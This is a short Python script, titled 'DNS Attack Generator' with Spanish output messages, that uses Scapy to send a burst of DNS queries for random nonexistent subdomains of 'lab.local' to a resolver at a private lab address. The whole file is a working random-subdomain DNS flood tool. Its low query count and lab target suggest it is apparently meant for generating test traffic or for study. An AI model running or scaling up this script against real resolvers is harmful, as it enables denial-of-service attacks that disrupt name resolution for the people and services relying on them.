from scapy.all import IP, UDP, DNS, DNSQR, send
import random, string, time

DNS_RESOLVER = "172.40.0.20"
DOMAIN = "lab.local"
NUM_QUERIES = 30
DELAY = 0.1

def random_subdomain(length=8):
    return "".join(random.choices(string.ascii_lowercase + string.digits, k=length))

print("=" * 65)
print("  DNS Attack Generator")
print(f"  Objetivo  : {DNS_RESOLVER}")
print(f"  Dominio   : {DOMAIN}")
print(f"  Consultas : {NUM_QUERIES}")
print("=" * 65)

for i in range(NUM_QUERIES):
    sub = random_subdomain()
    fqdn = f"{sub}.{DOMAIN}"
    pkt = IP(dst=DNS_RESOLVER)/UDP(dport=53)/DNS(rd=1, qd=DNSQR(qname=fqdn, qtype="A"))
    send(pkt, verbose=0)
    print(f"[{i+1}/{NUM_QUERIES}] Enviada: {fqdn}")
    time.sleep(DELAY)

print(f"\nRafaga completada: {NUM_QUERIES} consultas a subdominios inexistentes de {DOMAIN}")